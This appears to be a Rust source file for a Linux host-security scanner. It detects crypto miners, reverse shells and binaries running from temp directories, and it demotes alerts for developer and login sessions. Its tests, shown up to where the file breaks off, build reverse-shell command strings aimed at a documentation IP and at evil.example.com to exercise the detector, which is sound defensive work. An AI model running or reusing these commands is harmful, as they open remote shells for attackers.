    /// Owner uid of the running executable's inode and of its parent
    /// directory.
    fn exe_owners(&self, pid: u32, exe_path: &str) -> Option<(u32, u32)>;
    /// Home directory of `uid`.
    fn home_dir(&self, uid: u32) -> Option<String>;
}

/// The live `/proc` view.
struct LiveProc;

impl ProcView for LiveProc {
    fn node(&self, pid: u32) -> Option<ProcNode> {
        read_proc_node(pid)
    }

    fn exe_owners(&self, pid: u32, exe_path: &str) -> Option<(u32, u32)> {
        use std::os::unix::fs::MetadataExt;
        let clean = exe_path.strip_suffix(" (deleted)").unwrap_or(exe_path);
        // The running image; once the process has exited, the file itself.
        let file = std::fs::metadata(format!("/proc/{}/exe", pid))
            .or_else(|_| std::fs::symlink_metadata(clean))
            .ok()?;
        let dir = std::fs::metadata(std::path::Path::new(clean).parent()?).ok()?;
        Some((file.uid(), dir.uid()))
    }

    fn home_dir(&self, uid: u32) -> Option<String> {
        nix::unistd::User::from_uid(nix::unistd::Uid::from_raw(uid))
            .ok()
            .flatten()
            .map(|u| u.dir.to_string_lossy().to_string())
    }
}

/// Mark an event log-only: severity Info, routed by severity (Info -> Log)
/// instead of the per-type `kill` override via the response engine's
/// `degraded_by_dev_parent` short-circuit.
fn log_only(mut event: ThreatEvent, reason: &str) -> ThreatEvent {
    event.severity = ThreatSeverity::Info;
    event
        .details
        .insert("degraded_by_dev_parent".into(), "true".into());
    event.details.insert("response_hint".into(), "log".into());
    event
        .details
        .insert("demotion_reason".into(), reason.to_string());
    event
}

/// Event types `protect_user_sessions` may demote: low-confidence
/// heuristics only. Reverse shells to public targets and token-matched
/// miners stay kill-bound even inside a session.
fn is_session_protectable(event: &ThreatEvent) -> bool {
    matches!(event.threat_type, ThreatType::SuspiciousBinary)
}

/// Login-user uid range `(UID_MIN, UID_MAX)` from `/etc/login.defs` content,
/// defaulting to (1000, 60000). UID_MAX keeps `nobody` (65534) out.
fn parse_login_defs_uid_range(content: &str) -> (u32, u32) {
    let mut min = 1000;
    let mut max = 60000;
    for line in content.lines() {
        let mut parts = line.split_whitespace();
        match (
            parts.next(),
            parts.next().and_then(|v| v.parse::<u32>().ok()),
        ) {
            (Some("UID_MIN"), Some(v)) => min = v,
            (Some("UID_MAX"), Some(v)) => max = v,
            _ => {}
        }
    }
    if max < min {
        max = u32::MAX;
    }
    (min, max)
}

fn login_uid_range() -> (u32, u32) {
    static RANGE: OnceLock<(u32, u32)> = OnceLock::new();
    *RANGE.get_or_init(|| {
        parse_login_defs_uid_range(&std::fs::read_to_string("/etc/login.defs").unwrap_or_default())
    })
}

/// Demote a kill-bound event to Medium/alert.
///
/// The response engine routes any event tagged `degraded_by_dev_parent: true`
/// through severity defaults (Medium -> Alert) instead of the per-type
/// `kill` override, so every demotion sets that tag; `demotion_reason` says
/// which safety pin fired.
fn demote_to_alert(mut event: ThreatEvent, reason: &str) -> ThreatEvent {
    if event.severity > ThreatSeverity::Medium {
        event
            .details
            .insert("severity_pre_demotion".into(), event.severity.to_string());
        event.severity = ThreatSeverity::Medium;
    }
    event
        .details
        .insert("degraded_by_dev_parent".into(), "true".into());
    event.details.insert("response_hint".into(), "alert".into());
    event
        .details
        .entry("demotion_reason".into())
        .or_insert_with(|| reason.to_string());
    event
}

/// Get the parent PID from /proc/[pid]/stat.
fn get_parent_pid(pid: u32) -> Option<u32> {
    let stat = std::fs::read_to_string(format!("/proc/{}/stat", pid)).ok()?;
    let close_paren = stat.rfind(')')?;
    let after_comm = &stat[close_paren + 2..];
    let fields: Vec<&str> = after_comm.split_whitespace().collect();
    // Field 0=state, 1=ppid
    fields.get(1)?.parse().ok()
}

/// Get a process name by PID from /proc/[pid]/comm.
fn get_process_name(pid: u32) -> Option<String> {
    std::fs::read_to_string(format!("/proc/{}/comm", pid))
        .ok()
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
}

/// Walk up the process tree from `pid`, returning the lowercased names of up
/// to `max_depth` ancestors (immediate parent first).
///
/// This is what lets the dev-parent allowlist see through process launchers:
/// Claude Code spawns work as `claude → uv → python3` (or `node → npx → …`),
/// so the dev tool is often a *grandparent*, not the immediate parent. Bounded
/// depth + a self-reference / pid<=1 stop guard prevents pathological loops.
fn process_ancestry_names(pid: u32, max_depth: usize) -> Vec<String> {
    let mut names = Vec::new();
    let mut current = pid;
    for _ in 0..max_depth {
        let ppid = match get_parent_pid(current) {
            Some(p) => p,
            None => break,
        };
        // Stop at the init process / on a malformed self- or zero-reference.
        if ppid == 0 || ppid == current {
            break;
        }
        if let Some(name) = get_process_name(ppid) {
            names.push(name.to_lowercase());
        }
        if ppid <= 1 {
            break;
        }
        current = ppid;
    }
    names
}

/// Enrich a threat event with parent process info.
fn enrich_with_parent(mut event: ThreatEvent, pid: u32) -> ThreatEvent {
    if let Some(ppid) = get_parent_pid(pid) {
        event = event.with_detail("parent_pid", ppid.to_string());
        if let Some(pname) = get_process_name(ppid) {
            event = event.with_detail("parent_name", pname);
        }
    }
    event
}

/// Process scanning module: detects crypto miners, reverse shells, and
/// suspicious binaries running from temp directories.
pub struct ProcessModule {
    config: ProcessConfig,
    /// Compiled `benign_exec_patterns` (invalid entries skipped).
    benign_exec: Vec<Regex>,
    /// Login-user uid range `(UID_MIN, UID_MAX)`.
    login_uids: (u32, u32),
}

impl ProcessModule {
    pub fn new(config: ProcessConfig) -> Self {
        Self::with_uid_range(config, login_uid_range())
    }

    /// Construct with an explicit login-user uid range (tests).
    fn with_uid_range(config: ProcessConfig, login_uids: (u32, u32)) -> Self {
        let benign_exec = config
            .benign_exec_patterns
            .iter()
            .filter_map(|p| match Regex::new(p) {
                Ok(re) => Some(re),
                Err(e) => {
                    warn!(pattern = %p, error = %e, "Ignoring invalid process.benign_exec_patterns entry");
                    None
                }
            })
            .collect();
        Self {
            config,
            benign_exec,
            login_uids,
        }
    }

    fn is_login_uid(&self, uid: u32) -> bool {
        uid >= self.login_uids.0 && uid <= self.login_uids.1
    }

    /// True if `exe_path` matches a benign build/test artefact pattern and
    /// the process belongs to root or a login user. Service accounts never
    /// get the exemption (a compromised daemon could otherwise drop its
    /// payload under `/tmp/go-build1/`).
    fn matches_benign_pattern(&self, exe_path: &str, uid: u32) -> bool {
        if uid != 0 && !self.is_login_uid(uid) {
            return false;
        }
        let clean = exe_path.strip_suffix(" (deleted)").unwrap_or(exe_path);
        self.benign_exec.iter().any(|re| re.is_match(clean))
    }

    /// /tmp is world-writable, so a path pattern alone proves nothing.
    /// A benign-pattern binary is a build artefact only if (i) the binary
    /// and its directory are owned by the process uid and (ii) a build tool
    /// is among its ancestors. Returns that build tool's comm.
    fn build_artifact_ancestor(&self, proc: &ProcInfo, view: &dyn ProcView) -> Option<String> {
        let exe = proc.exe.as_deref()?;
        if !self.matches_benign_pattern(exe, proc.uid) {
            return None;
        }
        let (file_uid, dir_uid) = view.exe_owners(proc.pid, exe)?;
        if file_uid != proc.uid || dir_uid != proc.uid {
            return None;
        }
        let home = view.home_dir(proc.uid);
        // The artefact itself may have exited already (test binaries are
        // short-lived): its parent comes from the process list.
        find_build_tool_ancestor(proc.pid, proc.uid, home.as_deref(), |p| {
            if p == proc.pid {
                Some(snapshot_node(proc))
            } else {
                view.node(p)
            }
        })
    }

    /// v4 WP-D: demote a kill-bound event when its process belongs to a
    /// login user and descends from an interactive session. `session` is the
    /// result of `find_session_ancestor` for the event's pid.
    fn maybe_protect_user_session(
        &self,
        event: ThreatEvent,
        uid: u32,
        session: Option<String>,
    ) -> ThreatEvent {
        if !self.config.protect_user_sessions
            || !is_session_protectable(&event)
            || event.severity <= ThreatSeverity::Medium
            || !self.is_login_uid(uid)
        {
            return event;
        }
        let Some(ancestor) = session else {
            return event;
        };
        debug!(
            session_ancestor = %ancestor,
            uid,
            "Process event demoted to medium/alert (protected user session)"
        );
        demote_to_alert(event, "protected_user_session")
            .with_detail("protected_user_session", "true")
            .with_detail("session_ancestor", ancestor)
    }

    /// Enumerate all processes and return their ProcInfo, skipping any that
    /// fail to read (e.g., because the process exited).
    fn enumerate_processes(&self) -> Vec<ProcInfo> {
        let pids = list_pids();
        let mut procs = Vec::with_capacity(pids.len());

        for pid in pids {
            match read_proc_info(pid) {
                Ok(info) => procs.push(info),
                Err(e) => {
                    debug!(pid = pid, error = %e, "Failed to read proc info, process may have exited");
                }
            }
        }

        procs
    }

    /// Estimate CPU usage percentage for a process by reading /proc/[pid]/stat.
    /// Uses total CPU time (utime + stime) relative to system uptime.
    fn estimate_cpu_percent(&self, pid: u32) -> Option<f64> {
        // Read /proc/[pid]/stat
        let stat_path = format!("/proc/{}/stat", pid);
        let stat_content = match std::fs::read_to_string(&stat_path) {
            Ok(c) => c,
            Err(_) => return None,
        };

        // The stat file format has the comm field in parens which can contain spaces.
        // Find the closing paren and parse fields after it.
        let close_paren = stat_content.rfind(')')?;
        let after_comm = &stat_content[close_paren + 2..]; // skip ") "
        let fields: Vec<&str> = after_comm.split_whitespace().collect();

        // Fields after comm (0-indexed from after the closing paren):
        // 0=state, 1=ppid, ..., 11=utime, 12=stime, 13=cutime, 14=cstime, ...19=starttime
        if fields.len() < 20 {
            return None;
        }

        let utime: u64 = fields[11].parse().ok()?;
        let stime: u64 = fields[12].parse().ok()?;
        let starttime: u64 = fields[19].parse().ok()?;

        // Read system uptime
        let uptime_content = std::fs::read_to_string("/proc/uptime").ok()?;
        let uptime_secs: f64 = uptime_content.split_whitespace().next()?.parse().ok()?;

        // Get clock ticks per second (typically 100 on Linux)
        let clk_tck: f64 = 100.0; // sysconf(_SC_CLK_TCK) is almost always 100 on Linux

        let total_time = utime + stime;
        let process_start_secs = starttime as f64 / clk_tck;
        let elapsed_secs = uptime_secs - process_start_secs;

        if elapsed_secs <= 0.0 {
            return None;
        }

        let cpu_percent = (total_time as f64 / clk_tck) / elapsed_secs * 100.0;
        Some(cpu_percent)
    }

    /// Detect crypto miner processes by name, cmdline patterns, and CPU usage.
    fn detect_crypto_miners(&self, processes: &[ProcInfo]) -> Vec<ThreatEvent> {
        let mut threats = Vec::new();

        for proc in processes {
            let name_lower = proc.name.to_lowercase();
            let cmdline_joined = proc.cmdline.join(" ");

            let mut is_miner = false;
            let mut reason = String::new();

            // Check process name against known miner names (case-insensitive substring)
            for miner_name in &self.config.miner_names {
                let miner_lower = miner_name.to_lowercase();
                if name_lower.contains(&miner_lower) {
                    is_miner = true;
                    reason = format!(
                        "Process name '{}' matches known miner '{}'",
                        proc.name, miner_name
                    );
                    break;
                }
            }

            // Check argv for real mining evidence (whole-token match).
            if !is_miner {
                if let Some(why) = match_miner_cmdline(&proc.cmdline) {
                    is_miner = true;
                    reason = format!(
                        "Command line has {}: {}",
                        why,
                        truncate_string(&cmdline_joined, 200)
                    );
                }
            }

            // Check CPU usage if above threshold
            if !is_miner {
                if let Some(cpu_pct) = self.estimate_cpu_percent(proc.pid) {
                    if cpu_pct >= self.config.miner_cpu_threshold {
                        // High CPU alone isn't a miner, but combined with suspicious traits
                        // we should check more carefully. For now, only flag if it has some
                        // miner-like characteristics we might have missed.
                        debug!(
                            pid = proc.pid,
                            name = %proc.name,
                            cpu_percent = cpu_pct,
                            "High CPU process detected but no miner signature found"
                        );
                    }
                }
            }

            if is_miner {
                let cpu_str = self
                    .estimate_cpu_percent(proc.pid)
                    .map(|c| format!("{:.1}%", c))
                    .unwrap_or_else(|| "unknown".to_string());

                let exe_str = proc.exe.as_deref().unwrap_or("unknown");

                let description = format!(
                    "Crypto miner detected: PID {} ({}) - {}",
                    proc.pid, proc.name, reason
                );

                let event = ThreatEvent::new(ThreatType::CryptoMiner, "process", &description)
                    .with_severity(ThreatSeverity::High)
                    .with_detail("pid", proc.pid.to_string())
                    .with_detail("name", &proc.name)
                    .with_detail("exe", exe_str)
                    .with_detail("cpu_usage", &cpu_str)
                    .with_detail("uid", proc.uid.to_string())
                    .with_detail("cmdline", truncate_string(&cmdline_joined, 500));
                let event = enrich_with_parent(event, proc.pid);

                debug!(
                    pid = proc.pid,
                    name = %proc.name,
                    cpu = %cpu_str,
                    "Crypto miner detected"
                );

                threats.push(event);
            }
        }

        threats
    }

    /// Check if a process has network socket file descriptors.
    fn has_socket_fds(&self, pid: u32) -> bool {
        let fd_dir = format!("/proc/{}/fd", pid);
        let entries = match std::fs::read_dir(&fd_dir) {
            Ok(e) => e,
            Err(_) => return false,
        };

        for entry in entries.flatten() {
            if let Ok(target) = std::fs::read_link(entry.path()) {
                let target_str = target.to_string_lossy();
                if target_str.starts_with("socket:") {
                    return true;
                }
            }
        }

        false
    }

    /// Get the remote IP of any socket connection for a process by reading
    /// /proc/[pid]/net/tcp and matching inodes from /proc/[pid]/fd.
    fn get_process_remote_ips(&self, pid: u32) -> Vec<String> {
        let mut remote_addrs = Vec::new();

        // Collect socket inodes from fd
        let fd_dir = format!("/proc/{}/fd", pid);
        let mut socket_inodes: Vec<String> = Vec::new();

        if let Ok(entries) = std::fs::read_dir(&fd_dir) {
            for entry in entries.flatten() {
                if let Ok(target) = std::fs::read_link(entry.path()) {
                    let target_str = target.to_string_lossy().to_string();
                    if let Some(inode) = target_str
                        .strip_prefix("socket:[")
                        .and_then(|s| s.strip_suffix(']'))
                    {
                        socket_inodes.push(inode.to_string());
                    }
                }
            }
        }

        if socket_inodes.is_empty() {
            return remote_addrs;
        }

        // Read /proc/net/tcp and /proc/net/tcp6 to find connections matching inodes
        for tcp_path in &["/proc/net/tcp", "/proc/net/tcp6"] {
            let content = match std::fs::read_to_string(tcp_path) {
                Ok(c) => c,
                Err(_) => continue,
            };

            for line in content.lines().skip(1) {
                let fields: Vec<&str> = line.split_whitespace().collect();
                if fields.len() < 10 {
                    continue;
                }

                // Field 9 (0-indexed) is the inode
                let inode = fields[9];
                if socket_inodes.contains(&inode.to_string()) {
                    // Parse the remote address
                    if let Ok((_, _, remote_ip, remote_port, state)) =
                        crate::util::proc_parse::parse_tcp_line(line)
                    {
                        if state == crate::util::proc_parse::tcp_state::ESTABLISHED
                            && !crate::util::ip::is_private(&remote_ip)
                        {
                            remote_addrs.push(format!("{}:{}", remote_ip, remote_port));
                        }
                    }
                }
            }
        }

        remote_addrs
    }

    /// v2.6.2: if a reverse-shell match's `parent_name` detail is in the
    /// dev-parent allowlist (and strict mode is off), demote severity to
    /// Medium and stamp `degraded_by_dev_parent: true`. This is the
    /// safety pin for incident 20260509004453373-1434: a developer
    /// running a loopback test under Claude/VS Code/etc shouldn't have
    /// their shell killed when the cmdline merely *resembles* a reverse
    /// shell. Threat is still recorded — only the auto-action is softened.
    ///
    /// Demotion mechanics:
    /// - severity: Critical → Medium (the severity-based response default
    ///   for Medium is `Alert`, see ResponseEngine::determine_action)
    /// - `degraded_by_dev_parent: true` detail
    /// - `severity_pre_demotion: critical` detail (audit trail)
    /// - `response_hint: alert` detail
    ///
    /// Note: a per-threat-type `[response.overrides] reverse_shell = "kill"`
    /// would normally still force kill. We can't override that from the
    /// detector module without a circular dependency, so the response
    /// engine reads the `degraded_by_dev_parent` detail (see ResponseEngine).
    /// `ancestry` is the lowercased ancestor-name chain from
    /// `process_ancestry_names` (immediate parent first). We demote if ANY
    /// ancestor is an allowlisted dev tool — not just the immediate parent —
    /// so a process launched as `claude → uv → python3` is still recognised as
    /// running under a dev session. This is the fix for the grandparent gap
    /// that let the `backfill_13f.py` kill through (`uv` was the direct parent).
    fn maybe_demote_for_dev_parent(
        &self,
        mut event: ThreatEvent,
        dev_parent_set: &std::collections::HashSet<String>,
        ancestry: &[String],
    ) -> ThreatEvent {
        if self.config.strict_under_dev_tools || dev_parent_set.is_empty() {
            return event;
        }
        let matched = match ancestry.iter().find(|n| dev_parent_set.contains(*n)) {
            Some(n) => n.clone(),
            None => return event,
        };
        event
            .details
            .insert("dev_parent_ancestor".into(), matched.clone());
        let event = demote_to_alert(event, "dev_parent");
        debug!(
            dev_parent_ancestor = %matched,
            "Reverse-shell match demoted to medium/alert (dev parent in ancestry)"
        );
        event
    }

    /// Detect reverse shell processes: shells with network socket FDs or
    /// suspicious cmdline patterns.
    fn detect_reverse_shells(&self, processes: &[ProcInfo]) -> Vec<ThreatEvent> {
        let mut threats = Vec::new();

        if !self.config.detect_reverse_shells {
            return threats;
        }

        // v2.6.2: precompute lower-cased dev-parent allowlist set for
        // O(1) lookup. Skip path-like / whitespace entries (already warned
        // about by config validation).
        let dev_parent_set: std::collections::HashSet<String> = self
            .config
            .dev_parent_allowlist
            .iter()
            .filter_map(|p| {
                let t = p.trim();
                if t.is_empty() || t.contains('/') || t.contains('\\') {
                    None
                } else {
                    Some(t.to_lowercase())
                }
            })
            .collect();

        for proc in processes {
            let name_lower = proc.name.to_lowercase();
            let cmdline_joined = proc.cmdline.join(" ");
            let cmdline_lower = cmdline_joined.to_lowercase();

            // v2.6.2: proximity-based signature match (replaces v2.6.1
            // single-substring matcher that false-positived on benign
            // `import socket` Python scripts — incident 20260509004453373-1434).
            let sig_match = match_reverse_shell(&cmdline_lower);

            if let Some(m) = sig_match {
                let sig_name = m.name;
                let description = format!(
                    "Reverse shell pattern in cmdline: PID {} ({}) matched signature '{}'",
                    proc.pid, proc.name, sig_name
                );

                let mut event = ThreatEvent::new(ThreatType::ReverseShell, "process", &description)
                    .with_severity(ThreatSeverity::Critical)
                    .with_detail("pid", proc.pid.to_string())
                    .with_detail("name", &proc.name)
                    .with_detail("uid", proc.uid.to_string())
                    .with_detail("matched_pattern", sig_name)
                    .with_detail("matched_snippet", truncate_string(&m.snippet, 200))
                    .with_detail("cmdline", truncate_string(&cmdline_joined, 500))
                    .with_detail("detection_method", "cmdline_pattern");
                // v4 WP-D: a /dev/tcp socket to a LAN/Docker address is a
                // port probe far more often than a shell; record it, never
                // kill for it. Public targets stay critical.
                if m.devtcp_scope == Some(DevTcpScope::Private) {
                    event = demote_to_alert(event, "devtcp_private_target")
                        .with_detail("devtcp_target_scope", "private");
                }
                let event = enrich_with_parent(event, proc.pid);
                let ancestry = process_ancestry_names(proc.pid, 16);
                let event = self.maybe_demote_for_dev_parent(event, &dev_parent_set, &ancestry);

                debug!(
                    pid = proc.pid,
                    name = %proc.name,
                    signature = sig_name,
                    severity = %event.severity,
                    "Reverse shell detected via cmdline signature"
                );

                threats.push(event);
                continue;
            }

            // Second check: a *true shell* process with network socket FDs.
            // Interpreters (python/perl/ruby/php) are deliberately excluded
            // here — they reach this point only via the precise cmdline
            // signature above. A bare socket to a public IP is normal for an
            // interpreter (HTTP client, data script) and must not be treated
            // as a reverse shell on its own.
            let is_true_shell = TRUE_SHELL_NAMES
                .iter()
                .any(|s| name_lower == *s || name_lower.starts_with(&format!("{}.", s)));

            if !is_true_shell {
                // Interpreters reach here when they hold sockets but their
                // cmdline didn't match a reverse-shell signature — i.e. a
                // normal network client. Trace it (so we can audit what the
                // narrowed heuristic now lets through) and move on.
                if INTERPRETER_NAMES.iter().any(|s| name_lower == *s) {
                    debug!(
                        pid = proc.pid,
                        name = %proc.name,
                        "Interpreter with sockets but no reverse-shell signature; not flagging"
                    );
                }
                continue;
            }

            // Skip known legitimate tools that use python/shell with sockets.
            // Check the full cmdline (not just process name) because tools like
            // certbot run as "python3 /snap/certbot/.../certbot".
            let is_legitimate_tool = KNOWN_LEGITIMATE_TOOLS
                .iter()
                .any(|tool| cmdline_lower.contains(tool));

            if is_legitimate_tool {
                debug!(
                    pid = proc.pid,
                    name = %proc.name,
                    cmdline = %truncate_string(&cmdline_joined, 120),
                    "Skipping known legitimate tool with network sockets"
                );
                continue;
            }

            // Check if this shell has socket file descriptors
            if self.has_socket_fds(proc.pid) {
                // Try to find the remote IP it's connected to
                let remote_ips = self.get_process_remote_ips(proc.pid);

                if !remote_ips.is_empty() {
                    let remotes_str = remote_ips.join(", ");
                    let description = format!(
                        "Reverse shell detected: PID {} ({}) connected to {}",
                        proc.pid, proc.name, remotes_str
                    );

                    let event = ThreatEvent::new(ThreatType::ReverseShell, "process", &description)
                        .with_severity(ThreatSeverity::Critical)
                        .with_detail("pid", proc.pid.to_string())
                        .with_detail("name", &proc.name)
                        .with_detail("remote_addresses", &remotes_str)
                        .with_detail("uid", proc.uid.to_string())
                        .with_detail("cmdline", truncate_string(&cmdline_joined, 500))
                        .with_detail("detection_method", "socket_fd");
                    let event = enrich_with_parent(event, proc.pid);
                    let ancestry = process_ancestry_names(proc.pid, 16);
                    let event = self.maybe_demote_for_dev_parent(event, &dev_parent_set, &ancestry);

                    debug!(
                        pid = proc.pid,
                        name = %proc.name,
                        remotes = %remotes_str,
                        "Reverse shell detected via socket FD"
                    );

                    threats.push(event);
                } else {
                    // Shell has sockets but none connected to public IPs -
                    // could be local, skip
                    debug!(
                        pid = proc.pid,
                        name = %proc.name,
                        "Shell with sockets but no public remote connections"
                    );
                }
            }
        }

        threats
    }

    /// Detect binaries running from suspicious directories or with deleted executables.
    ///
    /// Deleted binaries in standard system paths (/usr/bin, /usr/sbin, etc.) are
    /// normal after a package update — the old process keeps the deleted binary in
    /// memory until restarted. We only flag deleted binaries in non-standard paths.
    fn detect_suspicious_binaries(&self, processes: &[ProcInfo]) -> Vec<ThreatEvent> {
        self.detect_suspicious_binaries_with(processes, &LiveProc)
    }

    fn detect_suspicious_binaries_with(
        &self,
        processes: &[ProcInfo],
        view: &dyn ProcView,
    ) -> Vec<ThreatEvent> {
        let mut threats = Vec::new();

        /// Standard system directories where a "(deleted)" exe is normal
        /// (package upgrades replace the binary while the old process runs).
        const SAFE_DELETED_PREFIXES: &[&str] = &[
            "/usr/bin/",
            "/usr/sbin/",
            "/usr/lib/",
            "/usr/libexec/",
            "/bin/",
            "/sbin/",
            "/lib/",
            "/snap/",
        ];

        for proc in processes {
            let exe_path = match &proc.exe {
                Some(e) => e,
                None => continue,
            };

            // v4 WP-D: verified build/test artefacts (go test binaries,
            // cargo test, pytest temp dirs, ...) are recorded at Info and
            // never actioned. Unverified pattern matches fall through to the
            // normal checks.
            if let Some(tool) = self.build_artifact_ancestor(proc, view) {
                debug!(
                    pid = proc.pid,
                    name = %proc.name,
                    exe = %exe_path,
                    build_tool = %tool,
                    "Benign build artefact (log only)"
                );
                let event = ThreatEvent::new(
                    ThreatType::SuspiciousBinary,
                    "process",
                    format!(
                        "Build artefact running from temp dir: PID {} ({}) under '{}': {}",
                        proc.pid, proc.name, tool, exe_path
                    ),
                )
                .with_target(exe_path)
                .with_detail("pid", proc.pid.to_string())
                .with_detail("name", &proc.name)
                .with_detail("exe", exe_path)
                .with_detail("uid", proc.uid.to_string())
                .with_detail("benign_build_artifact", "true")
                .with_detail("build_tool_ancestor", tool);
                threats.push(log_only(event, "benign_build_artifact"));
                continue;
            }

            let mut suspicious = false;
            let mut reason = String::new();

            // Check if binary has been deleted
            if exe_path.ends_with(" (deleted)") {
                let clean_path = exe_path.strip_suffix(" (deleted)").unwrap_or(exe_path);

                // Deleted binaries in standard system paths are normal after
                // package updates (e.g., python3.12 upgraded by unattended-upgrades).
                let in_safe_dir = SAFE_DELETED_PREFIXES
                    .iter()
                    .any(|prefix| clean_path.starts_with(prefix));

                if !in_safe_dir {
                    suspicious = true;
                    reason = format!("Binary has been deleted from disk: {}", exe_path);
                } else {
                    debug!(
                        pid = proc.pid,
                        name = %proc.name,
                        exe = %exe_path,
                        "Ignoring deleted binary in standard path (likely package update)"
                    );
                }
            }

            // Check if exe path starts with any suspicious directory
            if !suspicious {
                // Strip " (deleted)" suffix if present for path checking
                let clean_path = exe_path.strip_suffix(" (deleted)").unwrap_or(exe_path);

                // AppImages mount via FUSE to /tmp/.mount_<name>.<rand>/
                // and run from standard internal paths — not suspicious.
                let is_appimage = clean_path.starts_with("/tmp/.mount_");

                if !is_appimage {
                    for dir in &self.config.suspicious_dirs {
                        if clean_path.starts_with(dir.as_str()) {
                            suspicious = true;
                            reason = format!(
                                "Binary running from suspicious directory '{}': {}",
                                dir, exe_path
                            );
                            break;
                        }
                    }
                }
            }

            if suspicious {
                let cmdline_joined = proc.cmdline.join(" ");

                let description = format!(
                    "Suspicious binary: PID {} ({}) - {}",
                    proc.pid, proc.name, reason
                );

                let event = ThreatEvent::new(ThreatType::SuspiciousBinary, "process", &description)
                    .with_severity(ThreatSeverity::High)
                    .with_target(exe_path)
                    .with_detail("pid", proc.pid.to_string())
                    .with_detail("name", &proc.name)
                    .with_detail("exe", exe_path)
                    .with_detail("uid", proc.uid.to_string())
                    .with_detail("cmdline", truncate_string(&cmdline_joined, 500))
                    .with_detail("reason", &reason);
                let event = enrich_with_parent(event, proc.pid);

                debug!(
                    pid = proc.pid,
                    name = %proc.name,
                    exe = %exe_path,
                    "Suspicious binary detected"
                );

                threats.push(event);
            }
        }

        threats
    }
}

/// Truncate a string to the given max length, appending "..." if truncated.
fn truncate_string(s: &str, max_len: usize) -> String {
    if s.len() <= max_len {
        s.to_string()
    } else {
        // Find a valid UTF-8 char boundary at or before max_len to avoid panic.
        let mut end = max_len;
        while end > 0 && !s.is_char_boundary(end) {
            end -= 1;
        }
        format!("{}...", &s[..end])
    }
}

#[async_trait]
impl ScanModule for ProcessModule {
    fn name(&self) -> &str {
        "process"
    }

    async fn scan(&self) -> Result<Vec<ThreatEvent>> {
        debug!(
            "Running process scan (miner_cpu_threshold={:.1}%)",
            self.config.miner_cpu_threshold
        );

        let my_pid = std::process::id();
        let my_exe = std::env::current_exe()
            .ok()
            .and_then(|p| p.to_str().map(|s| s.to_string()));
        let processes: Vec<ProcInfo> = self
            .enumerate_processes()
            .into_iter()
            .filter(|p| {
                // Skip our own PID.
                if p.pid == my_pid {
                    return false;
                }
                // Skip other instances of the aegis binary (e.g. daemon vs scan).
                if let (Some(ref my), Some(ref proc_exe)) = (&my_exe, &p.exe) {
                    let clean = proc_exe.strip_suffix(" (deleted)").unwrap_or(proc_exe);
                    if clean == my.as_str() {
                        return false;
                    }
                }
                true
            })
            .collect();
        debug!(
            process_count = processes.len(),
            "Enumerated running processes"
        );

        let mut threats = Vec::new();

        // Run all three detectors
        threats.extend(self.detect_crypto_miners(&processes));
        threats.extend(self.detect_reverse_shells(&processes));
        threats.extend(self.detect_suspicious_binaries(&processes));

        // v4 WP-D: never kill a login user's interactive-session work.
        // The process list as read at the start of this scan. A flagged
        // process may exit before it is judged (a `go test` binary lives for
        // milliseconds): its own entries in /proc are gone by then, so its
        // parent and start time come from here.
        let snapshot: std::collections::HashMap<u32, &ProcInfo> =
            processes.iter().map(|p| (p.pid, p)).collect();

        if self.config.protect_user_sessions {
            threats = threats
                .into_iter()
                .map(|t| {
                    let pid = t.details.get("pid").and_then(|p| p.parse::<u32>().ok());
                    match pid.and_then(|pid| snapshot.get(&pid).copied()) {
                        Some(p)
                            if is_session_protectable(&t)
                                && t.severity > ThreatSeverity::Medium
                                && self.is_login_uid(p.uid) =>
                        {
                            // A process whose audit session (inherited,
                            // unforgeable by non-root) belongs to a REMOTE
                            // logind session never gets session protection,
                            // even if it was daemonized out of its sshd chain
                            // (e.g. `tmux` started over SSH and detached).
                            // The parent shares it: it still answers when the
                            // process itself has already exited.
                            let remote = pid_in_remote_logind_session(p.pid)
                                || pid_in_remote_logind_session(p.ppid);
                            let session = if remote {
                                None
                            } else {
                                session_ancestor_of(p, read_proc_node)
                            };
                            self.maybe_protect_user_session(t, p.uid, session)
                        }
                        _ => t,
                    }
                })
                .collect();
        }

        // Pin each event to the exact process it names, so a kill can never
        // land on an unrelated process that was given the same pid later.
        for threat in &mut threats {
            let pid = threat
                .details
                .get("pid")
                .and_then(|p| p.parse::<u32>().ok());
            if let Some(p) = pid.and_then(|pid| snapshot.get(&pid)) {
                if p.start_time != 0 {
                    threat
                        .details
                        .insert("start_time".to_string(), p.start_time.to_string());
                }
            }
        }

        // Enrich threats with container info if applicable
        for threat in &mut threats {
            if let Some(pid_str) = threat.details.get("pid") {
                if let Ok(pid) = pid_str.parse::<u32>() {
                    if let Some(container) = crate::util::container::detect_container(pid) {
                        threat.container_id = Some(container.id.clone());
                        threat
                            .details
                            .insert("container_id".to_string(), container.id);
                        threat
                            .details
                            .insert("container_runtime".to_string(), container.runtime);
                        if let Some(name) = container.name {
                            threat.details.insert("container_name".to_string(), name);
                        }
                    }
                }
            }
        }

        super::log_scan_complete("process", threats.len());
        Ok(threats)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Build a fragment-assembled cmdline so static linters don't classify
    /// the Rust test source itself as the reverse-shell payload it asserts on.
    fn join(parts: &[&str]) -> String {
        parts.concat()
    }

    #[test]
    fn test_devtcp_localhost_is_not_reverse_shell() {
        // Health-check patterns that should NOT be flagged.
        let localhost_cmds = [
            join(&[
                "/bin/sh -c bash -c 'echo > ",
                "/dev/tcp/",
                "localhost/6333'",
            ]),
            join(&["bash -c 'echo > ", "/dev/tcp/", "127.0.0.1/8080'"]),
            join(&["sh -c echo > ", "/dev/tcp/", "::1/443"]),
            join(&["bash -c 'echo > ", "/dev/tcp/", "0.0.0.0/5432'"]),
        ];
        for cmd in &localhost_cmds {
            assert!(
                match_reverse_shell(&cmd.to_lowercase()).is_none(),
                "Localhost health-check should not match: {}",
                cmd
            );
        }
    }

    #[test]
    fn test_devtcp_remote_is_reverse_shell() {
        // Actual remote reverse shell — assembled from fragments.
        let cmd = join(&["bash ", "-i ", ">& ", "/dev/tcp/", "203.0.113.9/4444 0>&1"]);
        let m = match_reverse_shell(&cmd.to_lowercase());
        assert!(
            m.is_some(),
            "Remote TCP-pseudo-device payload should match: {}",
            cmd
        );
        assert_eq!(m.unwrap().devtcp_scope, Some(DevTcpScope::Public));

        // Hostname targets are treated as public.
        let cmd = join(&[
            "bash ",
            "-i ",
            ">& ",
            "/dev/tcp/",
            "evil.example.com/443 0>&1",
        ]);
        assert_eq!(
            match_reverse_shell(&cmd.to_lowercase())
                .unwrap()
                .devtcp_scope,
            Some(DevTcpScope::Public)
